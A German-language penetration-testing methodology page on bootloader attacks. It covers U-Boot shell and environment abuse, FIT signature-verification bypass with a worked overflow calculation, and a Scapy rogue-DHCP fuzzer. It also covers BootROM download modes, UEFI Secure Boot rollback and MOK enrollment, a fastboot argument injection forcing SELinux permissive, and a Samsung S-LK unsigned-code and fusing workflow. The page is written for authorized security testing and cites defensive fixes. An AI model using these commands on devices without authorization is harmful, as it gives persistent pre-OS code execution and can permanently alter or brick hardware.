# <span class="translation-source-anchor" id="bootloader-testing"></span>Bootloader-Tests

{{#include ../../banners/hacktricks-training.md}}

Die folgenden Schritte werden empfohlen, um Gerätestartkonfigurationen zu ändern und Bootloader wie U-Boot und UEFI-basierte Loader zu testen. Konzentrieren Sie sich darauf, frühzeitig Code auszuführen, Signatur- und Rollback-Schutzmaßnahmen zu bewerten und Wiederherstellungs- oder Netzwerkstartpfade auszunutzen.

Verwandtes Thema: Umgehung des MediaTek-Secure-Boots durch bl2_ext-Patching:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Schnelle Erfolge mit U-Boot und Missbrauch der Umgebung

1. Auf die Interpreter-Shell zugreifen
   - Drücken Sie während des Startvorgangs eine bekannte Unterbrechungstaste (häufig eine beliebige Taste, 0, die Leertaste oder eine boardspezifische „Magic“-Tastenkombination), bevor `bootcmd` ausgeführt wird, um zur U-Boot-Eingabeaufforderung zu gelangen.<sup>[[1]](#references)</sup>

2. Startzustand und Variablen untersuchen
   - Nützliche Befehle:
     - `printenv` (Umgebungsvariablen ausgeben)
     - `bdinfo` (Board-Informationen, Speicheradressen)
     - `help bootm; help booti; help bootz` (unterstützte Kernel-Startmethoden)
     - `help ext4load; help fatload; help tftpboot` (verfügbare Loader)

3. Bootargumente ändern, um eine Root-Shell zu erhalten
   - Fügen Sie `init=/bin/sh` hinzu, damit der Kernel statt des normalen Init-Prozesses eine Shell startet:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Vom TFTP-Server starten
   - Netzwerk konfigurieren und ein Kernel-/FIT-Image aus dem LAN abrufen:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Änderungen über die Umgebung dauerhaft speichern
   - Wenn der Umgebungsspeicher nicht schreibgeschützt ist, können Sie die Kontrolle dauerhaft sichern:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Prüfen Sie Variablen wie `bootcount`, `bootlimit`, `altbootcmd` und `boot_targets`, die Fallback-Pfade beeinflussen. Falsch konfigurierte Werte können wiederholte Unterbrechungen bis zur Shell ermöglichen.

6. Debug- und unsichere Funktionen prüfen
   - Achten Sie auf: `bootdelay` > 0, deaktiviertes `autoboot`, uneingeschränktes `usb start; fatload usb 0:1 ...`, die Möglichkeit, über die serielle Schnittstelle `loady`/`loads` zu verwenden, `env import` von nicht vertrauenswürdigen Medien sowie Kernel/Ramdisks, die ohne Signaturprüfung geladen werden.

7. Tests von U-Boot-Images und Verifizierung
   - Wenn die Plattform Secure Boot oder Verified Boot mit FIT-Images beansprucht, testen Sie sowohl unsignierte als auch manipulierte Images:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Fehlendes `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` oder das Verhalten älterer Versionen mit `verify=n` ermöglicht oft das Starten beliebiger Nutzdaten.
   - Gib dich nicht mit einem einfachen Allow-/Deny-Ergebnis zufrieden: Neuere FIT-Forschungen haben gezeigt, dass der Verifizierungspfad selbst eine Angriffsfläche vor der Authentifizierung sein kann. Führe Negativtests mit extern gespeicherten FIT-Daten (`data-offset`, `data-position`, `data-size`), der Auswahl signierter Konfigurationen, `loadables` und der Verarbeitung von Overlays / `extra-conf` durch.
   - Wenn du einen passenden Quellbaum hast, ist `test/vboot/vboot_test.sh` eine schnelle Möglichkeit, das FIT-Verifizierungsverhalten in der U-Boot-Sandbox nachzustellen, bevor du echte Hardware verwendest.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` und Script-Bootflows
   - In modernen U-Boot-Builds ist `bootcmd` oft nur ein Wrapper um Standard Boot. Dadurch können beschreibbare Medien, PXE oder SPI-Flash die eigentliche Vertrauensgrenze bilden, selbst wenn die sichtbare Umgebung harmlos wirkt.
   - Die `extlinux`-Bootmethode sucht unter `/` und `/boot` nach `extlinux/extlinux.conf`; die Script-Bootmethode sucht zuerst nach `boot.scr.uimg` und danach nach `boot.scr`. Beim Netzwerkstart kann der Skriptdateiname aus `boot_script_dhcp` stammen.
   - Nützliche Befehle zur ersten Analyse:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Zu testende Angriffsszenarien: vom Angreifer kontrollierte USB-/SD-Medien, die in `boot_targets` weiter oben stehen, eine beschreibbare `/boot/extlinux/extlinux.conf`, ein bösartiger TFTP-Server, der `boot.scr` bereitstellt, oder die Skriptausführung von SPI-Flash über `script_offset_f`.
   - Wenn die Plattform auf FIT-Verifizierung setzt, stelle sicher, dass Konfigurationen auf Konfigurationsebene signiert sind und nicht nur einzelne Images; `required-mode=all` ist sicherer, als irgendeinen einzelnen erforderlichen Schlüssel zu akzeptieren.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Externe FIT-Daten werden in SPL vor der Verifizierung kopiert

Beim Laden von FIT in SPL macht eine intakte Konfigurationssignatur Metadaten externer Nutzdaten nicht sicher. U-Boot nimmt `data-position`, `data-offset` und `data-size` von den signierten Konfigurationseigenschaften aus. In betroffenen `load_simple_fit()`-Pfaden leitet SPL aus diesen Feldern einen Quelloffset und eine Kopierlänge ab und ruft dann `info->read()` auf, **bevor** der Image-Hash geprüft wird. Ein präpariertes FIT auf beschreibbaren Bootmedien kann daher RAM überschreiben, ohne eine Signatur fälschen zu müssen. Die signierte Eigenschaft `load` legt normalerweise das Ziel fest. Ermittle daher zunächst, ob eine übergroße Kopie von dieser Adresse aus den Stack oder andere Steuerdaten erreichen kann.<sup>[[15]](#references)[[16]](#references)</sup>

Untersuche den tatsächlichen Loader und das Speichermapping des Boards, statt einen Flash-Lesevorgang anzunehmen: Der demonstrierte RAM-Loader rief `spl_ram_load_read()` und `memcpy()` auf. Halte am Aufrufort `fit_offset` und jede vom Reader hinzuaddierte FIT-Basisadresse fest, die Blocklänge des Loaders (`spl_get_bl_len(info)`), eine gegebenenfalls fork-spezifische Ausrichtung, den resultierenden `read_offset` und die Übertragungs-`size`, das Ziel `src_ptr` sowie die Speicherposition der gesicherten Rücksprungadresse. Prüfe, ob ein zusammenhängender, gemappter Quellbereich die erforderliche Kopierstrecke abdeckt, ob er das Ziel überlappt und ob die Bytes an der Quellposition einen Zeiger auf vom Angreifer kontrollierte FIT-Daten liefern können. Die allgemeine [Technik zum partiellen Überschreiben einer Rücksprungadresse](../../binary-exploitation/stack-overflow/ret2win/) ist anwendbar, wenn ein vollständiger Zeiger die Ausrichtungsbedingungen des Loaders nicht erfüllen kann.<sup>[[16]](#references)</sup>

Im 32-Bit-Testbuild für AST2600 der Forschenden war `src_ptr` gleich `0x80001000`, und die gesicherte Rücksprungadresse von `memcpy` befand sich bei `0x902ffe24`. Sie verwendeten einen modifizierten Upstream-Build mit OpenBMCs Hilfsfunktionen für Stack-Platzierung und Ausrichtung: Der RAM-Reader addierte eine FIT-Basis von `0x10000`, und diese Hilfsfunktionen rundeten den Quelloffset auf `ARCH_DMA_MINALIGN` (64 Byte) ab. Ein geeigneter Little-Endian-Zeiger bei `0x902fffe4` und eine Kopie, die ein Byte vor dem Ende abbrach, änderten nur die unteren drei Bytes der gesicherten Rücksprungadresse und ließen ihr bekanntes Null-High-Byte unverändert. Der Upstream-RAM-Loader verwendet hingegen eine Blocklänge von einem Byte. Diese 64-Byte-Ausrichtung und der Workaround mit partieller Überschreibung sind daher keine allgemeinen SPL-Anforderungen. Leite Adressen, Loader-Blocklänge und Kopierumfang für jeden Build neu her. In der ursprünglichen Berechnung unten bezeichnet `fit_offset` die effektive Addition der FIT-Basis durch den RAM-Reader und nicht unbedingt das Argument, das an `load_simple_fit()` übergeben wird.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Der Upstream-Fix begrenzt sowohl die rohe `data-size` als auch die **block-ausgerichtete** Übertragungsgröße vor `info->read()`. Der Overlay-Pfad übergibt die tatsächliche Pufferkapazität, während andere Aufrufer `CONFIG_SYS_BOOTM_LEN` verwenden. Dieser Wert ist jedoch nur eine großzügige Obergrenze und kein Beleg dafür, dass im Ziel tatsächlich so viel Speicher frei ist. Prüfen Sie bei der Bewertung eines Hersteller-Forks, ob diese Prüfungen vorhanden sind, und vergleichen Sie den zulässigen Kopierbereich mit dem tatsächlichen SPL-Stack und den reservierten Speicherbereichen des Boards.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Angriffsfläche beim Netzwerkstart (DHCP/PXE) und betrügerische Server

9. Fuzzing von PXE/DHCP-Parametern
   - Die veraltete BOOTP/DHCP-Verarbeitung von U-Boot hatte bereits Probleme mit der Speichersicherheit. Beispielsweise beschreibt CVE‑2024‑42040 eine Offenlegung von Speicherinhalten durch manipulierte DHCP-Antworten, über die Bytes aus dem U-Boot-Speicher über das Netzwerk nach außen gelangen können.<sup>[[4]](#references)</sup> Testen Sie die DHCP-/PXE-Codepfade mit überlangen Werten und Grenzfällen (Option 67 bootfile-name, Herstelleroptionen, Datei-/Servername-Felder) und achten Sie auf Hänger oder Datenlecks.
   - Minimales Scapy-Beispiel zum Testen von Bootparametern während des Netzwerkstarts:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Prüfen Sie außerdem, ob PXE-Dateinamenfelder ohne Bereinigung an die Shell- oder Loader-Logik übergeben werden, wenn sie mit Bereitstellungsskripten auf Betriebssystemebene verkettet werden.

10. Tests auf Befehlsinjektion über einen betrügerischen DHCP-Server
   - Richten Sie einen betrügerischen DHCP-/PXE-Dienst ein und versuchen Sie, Zeichen in Datei- oder Optionsfelder einzuschleusen, um Befehlsinterpreter in späteren Phasen der Bootkette zu erreichen. Metasploits DHCP-Auxiliary-Modul, `dnsmasq` oder eigene Scapy-Skripte eignen sich dafür gut. Isolieren Sie zuerst das Labornetzwerk.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>SoC-ROM-Wiederherstellungsmodi, die den normalen Start außer Kraft setzen

Viele SoCs bieten einen BootROM-„Loader“-Modus, der selbst bei ungültigen Flash-Images Code über USB/UART annimmt. Sind die Secure-Boot-Sicherungen nicht gesetzt, kann dies sehr früh in der Bootkette beliebige Codeausführung ermöglichen.

- NXP i.MX (serieller Download-Modus)
  - Tools: `uuu` (mfgtools3) oder `imx-usb-loader`.
  - Beispiel: Mit `imx-usb-loader u-boot.imx` ein angepasstes U-Boot in den RAM übertragen und ausführen.
- Allwinner (FEL)
  - Werkzeug: `sunxi-fel`.
  - Beispiel: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` oder `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Werkzeug: `rkdeveloptool`.
  - Beispiel: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`, um einen Loader bereitzustellen und ein angepasstes U-Boot hochzuladen.

Prüfen Sie, ob die Secure-Boot-eFuses/OTP des Geräts programmiert sind. Falls nicht, umgehen BootROM-Downloadmodi häufig jede übergeordnete Verifizierung (U-Boot, Kernel, Rootfs), indem sie Ihre Payload der ersten Stufe direkt aus SRAM/DRAM ausführen.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI-/PC-Klasse-Bootloader: Schnellprüfungen

11. Manipulation der ESP, Rollback- und Schlüsselregistrierungstests
   - EFI-Systempartition (ESP) einhängen und nach Bootloader-Komponenten suchen: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, Hersteller-Logo-Pfade.
   - Secure-Boot-Status und Schlüsseldatenbanken nach Möglichkeit aus dem Betriebssystem auslesen:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Befindet sich die Plattform im Setup-Modus, akzeptiert sie eine nicht authentifizierte Schlüsselregistrierung oder wird sie mit einem Test-/Standardschlüssel für die Plattform (PKfail-Klasse) ausgeliefert, kann ein lokaler Administrator oder Angreifer mit physischem Zugriff eigene KEK-/db-Schlüssel registrieren und Secure Boot weiterhin als „aktiviert“ erscheinen lassen, während beliebige EFI-Binärdateien gestartet werden.<sup>[[3]](#references)</sup>
   - Versuchen Sie, mit zurückgestuften oder bekanntermaßen verwundbaren, signierten Boot-Komponenten zu starten, wenn die Secure-Boot-Widerrufsliste (dbx) nicht aktuell ist. Wenn die Plattform alten Shims/Bootmanagern weiterhin vertraut, können Sie oft Ihren eigenen Kernel oder eine `grub.cfg` von der ESP laden, um Persistenz zu erlangen.
   - Unter Windows können auch gepatchte Hosts weiterhin verwundbare, signierte Bootmanager akzeptieren, wenn der Signierer `Microsoft Windows Production PCA 2011` in der Firmware-`dbx` fehlt, wie bei BlackX beobachtet.<sup>[[13]](#references)[[14]](#references)</sup> Ein Umgehungsangriff im Stil von Baton Drop kann einen Angreifer-MOK registrieren; ein legitimer Shim kann dann bei späteren Starts eine mit diesem Schlüssel signierte EFI-Nutzlast laden.<sup>[[12]](#references)[[13]](#references)</sup> Durch den späteren Widerruf des alten Windows-Signierers wird der registrierte MOK nicht entfernt, sodass der Shim-basierte Pfad fortbestehen kann, wenn diesem Shim weiterhin vertraut wird.<sup>[[12]](#references)</sup>
   - Prüfen Sie vor dem Testen dieses Rollback-Pfads auf einem autorisierten UEFI-Computer den **effektiven Firmware-Widerrufsstatus**, nicht nur den Windows-Updateverlauf.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft stellt diese schreibgeschützte PowerShell-Prüfung mit erhöhten Rechten für den 2011-Signierer in `dbx` bereit:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` ist lediglich ein Hinweis: Bestätigen Sie das konkrete signierte Boot-Element und weitere Widerrufe in einer wiederherstellbaren Testumgebung.<sup>[[12]](#references)[[14]](#references)</sup> Ein ausstehendes Registrierungsupdate oder ein abgelaufenes Signierzertifikat ist nicht gleichbedeutend mit einem abgeschlossenen Widerruf in `dbx`.<sup>[[13]](#references)[[14]](#references)</sup>

12. Tests mit veralteten Shim-/SBAT-/dbx-Widerrufen
   - Alte, von Microsoft signierte Shims und Hersteller-Forks können bei veralteten Widerrufslisten weiterhin als BYOVD-artiger Bootkit-Pfad dienen. Legen Sie in einer isolierten Testumgebung einen historisch verwundbaren Shim auf der ESP ab und versuchen Sie, Ihre eigene `grubx64.efi` oder Ihren Kernel per Chainload zu starten.<sup>[[11]](#references)</sup>
   - Schnelle Ersteinschätzung:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Wenn der Shim trotz Aufnahme in die Widerrufsliste weiterhin ausgeführt wird, sind die `dbx`-Updates der Firmware/des Betriebssystems veraltet oder es vertraut einem geforkten Loader, der die SBAT-Schutzmaßnahmen des Upstream-Projekts nie übernommen hat.

13. Fehler beim Parsen von Bootlogos (LogoFAIL-Klasse)
   - In mehreren OEM-/IBV-Firmwares gab es Schwachstellen beim Parsen von Bildern in DXE, die Bootlogos verarbeiten. Wenn ein Angreifer ein manipuliertes Bild an einem herstellerspezifischen Pfad auf der ESP ablegen (z. B. `\EFI\<vendor>\logo\*.bmp`) und einen Neustart durchführen kann, ist möglicherweise eine Codeausführung während des frühen Bootvorgangs möglich – selbst bei aktiviertem Secure Boot. Testen Sie, ob die Plattform vom Benutzer bereitgestellte Logos akzeptiert und ob diese Pfade vom Betriebssystem aus beschreibbar sind.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Vertrauenslücken bei Android/Qualcomm ABL + GBL (Android 16)

Prüfen Sie auf Android-16-Geräten, die Qualcomms ABL zum Laden der **Generic Bootloader Library (GBL)** verwenden, ob ABL die UEFI-App, die es von der Partition `efisp` lädt, **authentifiziert** . Wenn ABL lediglich prüft, ob eine UEFI-App **vorhanden** ist, und keine Signaturen überprüft, ermöglicht eine Schreibmöglichkeit auf `efisp` die **Ausführung unsignierten Codes vor dem Start des Betriebssystems** beim Booten.<sup>[[6]](#references)[[7]](#references)</sup>

Praktische Prüfungen und Angriffsmöglichkeiten:

- **efisp-Schreibprimitive**: Sie benötigen eine Möglichkeit, eine benutzerdefinierte UEFI-App in `efisp` zu schreiben (Root-/privilegierter Dienst, Fehler in einer OEM-App, Wiederherstellungs-/Fastboot-Pfad). Ohne dies ist die GBL-Ladelücke nicht direkt erreichbar.<sup>[[6]](#references)</sup>
- **fastboot-OEM-Argumentinjektion** (ABL-Fehler): Einige Builds akzeptieren zusätzliche Tokens in `fastboot oem set-gpu-preemption` und hängen sie an die Kernel-Befehlszeile an. Damit lässt sich ein permissiver SELinux-Modus erzwingen, wodurch Schreibzugriffe auf geschützte Partitionen möglich werden:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Wenn das Gerät gepatcht ist, sollte der Befehl zusätzliche Argumente zurückweisen.<sup>[[5]](#references)[[6]](#references)</sup>
- **Bootloader-Entsperrung über persistente Flags**: Eine Payload in einer Boot-Phase kann persistente Entsperrungs-Flags (z. B. `is_unlocked=1`, `is_unlocked_critical=1`) umschalten, um `fastboot oem unlock` ohne OEM-Server- oder Genehmigungsschranken nachzubilden. Dadurch ändert sich der Gerätezustand dauerhaft, und zwar nach dem nächsten Neustart.<sup>[[6]](#references)</sup>

Hinweise zur Abwehr und Triage:

- Prüfen Sie, ob ABL die Signatur der GBL-/UEFI-Payload aus `efisp` verifiziert. Falls nicht, behandeln Sie `efisp` als eine Persistenzfläche mit hohem Risiko.
- Prüfen Sie, ob die Fastboot-OEM-Handler von ABL gepatcht wurden, um die **Anzahl der Argumente zu validieren** und zusätzliche Tokens zurückzuweisen.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Überschreiben des S-LK-Callbacks für komprimierte Downloads und Sichern von KEY2

Der S-LK-PoC implementiert diesen lokalen USB-Pfad für Exynos `s5e8825` und `s5e9925`; allein anhand des Modellnamens lässt sich die Kompatibilität nicht feststellen.<sup>[[17]](#references)</sup> Dabei wird ein Loader über das Odin-Downloadprotokoll bereitgestellt, die Ausgabe des komprimierten Downloads so weit vorangetrieben, bis der USB-Antwort-Callback erreichbar ist, und dieser Callback durch einen Zeiger auf bereitgestellten Code ersetzt.<sup>[[19]](#references)</sup> Der Resolver leitet den Callback und das Pufferlayout ab sowie die Block-E/A-Routinen und die ausführbare Speicherzuordnung aus dem bereitgestellten LK-Image und weist unerwartete Layouts zurück; er kann jedoch nicht bestätigen, dass auf dem Gerät genau dieses Image läuft.<sup>[[18]](#references)</sup> Anders als bei einem nicht per Fuse gesicherten BootROM-Downloadpfad erlangt dieser Ansatz zunächst Codeausführung im laufenden Bootloader und ändert anschließend dessen Vertrauensstatus.<sup>[[19]](#references)[[21]](#references)</sup>

Verwenden Sie ein passendes Stock-Bootloader-Archiv und das PIT des Geräts sowie das von `sign_bl.py` erwartete Signiermaterial.<sup>[[20]](#references)</sup> Der Signierer prüft vor dem Schreiben der neu signierten Ausgaben die Produktidentität von BL/PIT und die Partitionsgrößen.<sup>[[20]](#references)</sup> Erstellen Sie den Rust-basierten Android-Resigner des Repositorys mit Cargo, bevor Sie den Signier-Workflow verwenden.<sup>[[17]](#references)</sup> Das Build-Skript ruft den Offset-Resolver auf und stellt den Bootloader und das PIT für seinen Loader zusammen; verwenden Sie keine Offsets oder Pakete aus einem anderen Build erneut.<sup>[[22]](#references)</sup> Mit libusb-Zugriff auf das Telefon im Odin-Modus sieht der dokumentierte Workflow wie folgt aus:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Der Loader validiert das Paket und die PIT-Zuordnungen und ruft den OTP-Dienst auf, um Secure Boot KEY2 zu schreiben und zu aktivieren; anschließend flasht er die Bootloader-Images und das PIT über die LK-Block-E/A-Routinen und prüft die Hashes durch erneutes Auslesen.<sup>[[21]](#references)</sup> **Der Fuse-Vorgang erfolgt vor dem Flashen**: Ein späterer Flash-Fehler kann dazu führen, dass sich der Vertrauensstatus ändert, ohne dass ein vollständiger Satz zueinander passender Images vorhanden ist.<sup>[[21]](#references)</sup> Betrachten Sie dies als einen Vorgang an der Bootkette, bei dem die Wiederherstellbarkeit zu berücksichtigen ist, und nicht als universelle Entsperrung für andere Samsung-Plattformen.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Vorsicht bei Hardware

Seien Sie beim Zugriff auf SPI-/NAND-Flash während des frühen Bootvorgangs vorsichtig (z. B. beim Erden von Pins, um Lesevorgänge zu umgehen), und ziehen Sie stets das Datenblatt des Flash-Speichers heran. Kurzschlüsse zum falschen Zeitpunkt können das Gerät oder den Programmierer beschädigen.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Hinweise und zusätzliche Tipps

- Versuchen Sie `env export -t ${loadaddr}` und `env import -t ${loadaddr}`, um Umgebungsdaten zwischen RAM und Speicher zu übertragen; bei einigen Plattformen lässt sich eine Umgebung ohne Authentifizierung von einem Wechseldatenträger importieren.
- Für Persistenz auf Linux-basierten Systemen, die über `extlinux.conf` starten, genügt es oft, die Zeile `APPEND` (zum Injizieren von `init=/bin/sh` oder `rd.break`) auf der Bootpartition zu ändern, sofern keine Signaturprüfungen erzwungen werden.
- Wenn das Zielsystem Dual-Slot- bzw. A/B-Updates verwendet, lies dir die Anti-Rollback- und Slot-Desynchronisierungstechniken in der [Übersicht zur Firmware-Analyse](README.md) durch, damit dir keine Vertrauenslücken entgehen, die nur den Updater betreffen und außerhalb des Bootloaders selbst liegen.
- Wenn die Userland-Umgebung `fw_printenv/fw_setenv` bereitstellt, überprüfe, ob `/etc/fw_env.config` zum tatsächlichen Speicherort der Umgebungsvariablen passt. Falsch konfigurierte Offsets ermöglichen das Lesen aus bzw. Schreiben in den falschen MTD-Bereich.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Methodik für Firmware-Sicherheitstests](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Finding LogoFAIL: Die Gefahren der Bildverarbeitung beim Systemstart](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Nicht vertrauenswürdige Plattformschlüssel gefährden Secure Boot im UEFI-Ökosystem](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Details zu CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preempted: Xiaomi mit zwei nicht bereinigten Zeichenfolgen entsperren](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Ein Exploit für den Qualcomm Snapdragon 8 Elite GBL ermöglicht Angreifern das Entsperren von Bootloadern](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Architektur des Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Weitergabe nicht vertrauenswürdiger Eingaben an die Kernel-Befehlszeile verhindern](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: Prüfung für den Befehl set-hw-fence-value hinzufügen](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Nicht bootfähig: Signaturprüfung von FIT in U-Boot aushebeln](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Schwachstellenhinweis VU#616257 – Von Microsoft signierte UEFI-Shim-Bootloader sind für eine Umgehung von Secure Boot anfällig](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus-UEFI-Bootkit: Mythos bestätigt](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: ein BlackLotus-ähnliches UEFI-Bootkit](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Verwaltung von Widerrufen des Windows Boot Manager bei Secure-Boot-Änderungen](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot-Patch: Größe externer Daten vor dem Einlesen begrenzen](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Versteckte beneFITs: Signaturprüfung in U-Boot SPL umgehen](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Laden nicht signierten Codes für S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Plattform-Offset-Auflösung in S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK-Odin-Loader und Fuse-Treiber](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK-Bootloader- und PIT-Signatur-Workflow](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK-Loader-Nutzlast](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Build-Skript für den S-LK-Loader](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
